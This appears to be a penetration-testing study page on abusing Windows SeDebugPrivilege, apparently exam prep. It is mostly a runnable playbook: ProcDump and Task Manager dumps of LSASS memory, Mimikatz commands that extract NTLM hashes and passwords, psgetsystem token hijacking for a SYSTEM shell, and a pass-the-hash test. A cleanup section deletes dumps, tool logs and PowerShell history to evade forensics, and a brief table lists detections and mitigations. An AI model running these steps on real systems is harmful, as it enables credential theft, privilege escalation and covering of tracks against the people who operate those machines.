# 12 — SeDebugPrivilege
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ WINPE_HUB]]

> [!TLDR]
> **WHEN:** Your user has `SeDebugPrivilege` (often assigned to Developers, Admins, or specific Service Accounts).
>
> **FLOW:** ELEVATE SHELL → DUMP LSASS (ProcDump) → EXTRACT CREDS (Mimikatz) **OR** IMPERSONATE SYSTEM PROCESS
>
> **PRIMARY CHECKS:** `whoami /priv`, `procdump.exe`, `mimikatz`, `psgetsystem`
>
> **GOAL:** Bypass memory protection to dump LSASS for credential extraction, or hijack a SYSTEM process token to gain a full SYSTEM shell.

---

## 🎯 OBJECTIVE

Exploit the ability to debug programs and access system memory. This privilege allows you to read the memory of protected processes (like `lsass.exe`) to extract cached credentials, or to spawn a child process that inherits the token of a SYSTEM-level parent process.

---

# 🔎 01 — DISCOVERY

## Automated

```powershell
# WinPEAS will flag this immediately
.\winPEAS.exe quiet cmd
```

## Manual

### Privilege Verification

```cmd
# Check current token privileges (Requires elevated shell)
whoami /priv
```

> [!CHECK]  
> **Look for:**
> - `SeDebugPrivilege` listed (It will show as **Disabled** by default, but is automatically enabled when an elevated process performs a debug operation).
> - Ensure you are running an **Elevated Command Prompt / PowerShell** (Run as Administrator).

---

# 🧭 02 — DECISION TREE

```text
                     SEDEBUG PRIVILEGE FOUND
                          │
                          ▼
                 Elevated Shell?
                    │           │
                   NO           YES
                    │           │
                    ▼           ▼
              Escalate to     Target Goal?
              Admin first         │
                    │      ┌──────┴──────┐
                    ▼      ▼             ▼
                 YES   Extract Creds  Get SYSTEM Shell
                          │             │
                          ▼             ▼
                    ProcDump LSASS  Find SYSTEM PID
                          │        (winlogon/lsass)
                          ▼             │
                    Mimikatz Dump       ▼
                          │      psgetsystem PoC
                          ▼             │
                    Extract Hashes      ▼
                          │      Verify whoami /priv
                          ▼
                    Pass-the-Hash
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — LSASS Memory Dumping (ProcDump + Mimikatz)

> [!WHEN]  
> You need to extract plaintext passwords or NTLM hashes of logged-on users.

### CHECK
```cmd
# Ensure lsass.exe is running
tasklist | findstr lsass.exe
```

### EXPLOIT
```cmd
# 1. Dump LSASS memory to a file
procdump.exe -accepteula -ma lsass.exe C:\Windows\Temp\lsass.dmp

# 2. Load dump in Mimikatz
mimikatz.exe
mimikatz # log
mimikatz # sekurlsa::minidump C:\Windows\Temp\lsass.dmp
mimikatz # sekurlsa::logonpasswords
```

### VERIFY
Look for the `msv`, `wdigest`, or `tspkg` sections in the Mimikatz output to find the target user's NTLM hash or plaintext password.

---

## Attack Vector 2 — SYSTEM Token Impersonation

> [!WHEN]  
> You want a direct `NT AUTHORITY\SYSTEM` shell without dumping credentials.

### CHECK
```cmd
# Find a SYSTEM-level process PID (e.g., winlogon.exe, services.exe, lsass.exe)
tasklist /v | findstr "System"
```

### EXPLOIT
```powershell
# 1. Load a token impersonation PoC (e.g., psgetsystem by decoder-it)
# GitHub: https://github.com/decoder-it/psgetsystem
Import-Module .\psgetsystem.ps1

# 2. Spawn a new process inheriting the SYSTEM token
# Example: Target winlogon.exe (PID 612)
[MyProcess]::CreateProcessFromParent(612, "cmd.exe", "")

# Alternative: Target lsass.exe dynamically
$lsass = Get-Process lsass
[MyProcess]::CreateProcessFromParent($lsass.Id, "cmd.exe", "")
```

### VERIFY
```cmd
whoami
whoami /priv
# Expected: nt authority\system
```

---

## Attack Vector 3 — GUI Method (Task Manager)

> [!WHEN]  
> You have RDP/GUI access and offensive binaries (ProcDump) are blocked or unavailable.

### EXPLOIT
1. Open **Task Manager** (`Ctrl+Shift+Esc`).
2. Navigate to the **Details** tab.
3. Locate `lsass.exe`.
4. Right-click → **Create dump file**.
5. Note the path (usually `C:\Users\forend\AppData\Local\Temp\lsass.DMP`).
6. Transfer the `.DMP` file to your attack machine and process it with Mimikatz (`sekurlsa::minidump`).

---

# 🧪 04 — VERIFICATION

After exploitation:

```cmd
# If using Token Impersonation
whoami
# Expected: nt authority\system

# If using LSASS Dump
# Verify the extracted hash works via NetExec or Evil-WinRM
netexec smb 172.16.5.25 -u forend -H <EXTRACTED_NTLM_HASH>
```

> [!SUCCESS]  
> You have successfully extracted domain credentials or achieved full SYSTEM control.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> LSASS dumps are massive forensic artifacts and will trigger EDR alerts immediately.

### Action
```cmd
# Delete the memory dump
del C:\Windows\Temp\lsass.dmp

# Clear Mimikatz logs
del mimikatz.log

# Clear PowerShell history
Remove-Item (Get-PSReadlineOption).HistorySavePath
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
SEDEBUG PRIVILEGE
│
├── Elevate Shell (Run as Admin)
├── Option A: ProcDump lsass.exe → Mimikatz → Hashes
├── Option B: Task Manager → Create Dump → Offline Mimikatz
└── Option C: psgetsystem → Inherit SYSTEM PID Token → Root Shell
```

---

# ⚡ 07 — QUICK REFERENCE

|Goal|Command|
|---|---|
|Check Privs|`whoami /priv \| findstr SeDebug`|
|Dump LSASS|`procdump.exe -accepteula -ma lsass.exe lsass.dmp`|
|Mimikatz Load|`sekurlsa::minidump lsass.dmp`|
|Mimikatz Extract|`sekurlsa::logonpasswords`|
|Find SYSTEM PID|`tasklist /v \| findstr "System"`|
|Impersonate (PS)|`[MyProcess]::CreateProcessFromParent(<PID>, "cmd.exe", "")`|

---

# 🛡️ 08 — DEFENSIVE NOTES

|Attack Vector|Detection|Mitigation|
|---|---|---|
|LSASS Dumping|Event ID 4656/4663 (Handle to lsass.exe)|Enable LSASS Protection (PPL); Credential Guard|
|ProcDump Exec|Process creation (procdump.exe)|AppLocker/WDAC blocking unsigned/sysinternals tools|
|Mimikatz Exec|Known signatures, Event ID 4688|EDR behavioral analysis; AMSI integration|
|Token Impersonation|Unusual parent-child process relationships|Monitor for `cmd.exe` spawned by `winlogon.exe`|

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **SeDebugPrivilege is a master key to process memory.** It doesn't just let you read files; it lets you read the *mind* of the operating system. If you can debug it, you can own it. Always check for this on developer or specialized service accounts.

> [!TLDR]  
> **1. Elevate Shell → 2. Verify SeDebug → 3. ProcDump LSASS (or Impersonate SYSTEM PID) → 4. Extract Creds / Get Shell → 5. Clean Up.**

---

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ WINPE_HUB]]  ·  Manual home → [[README]]

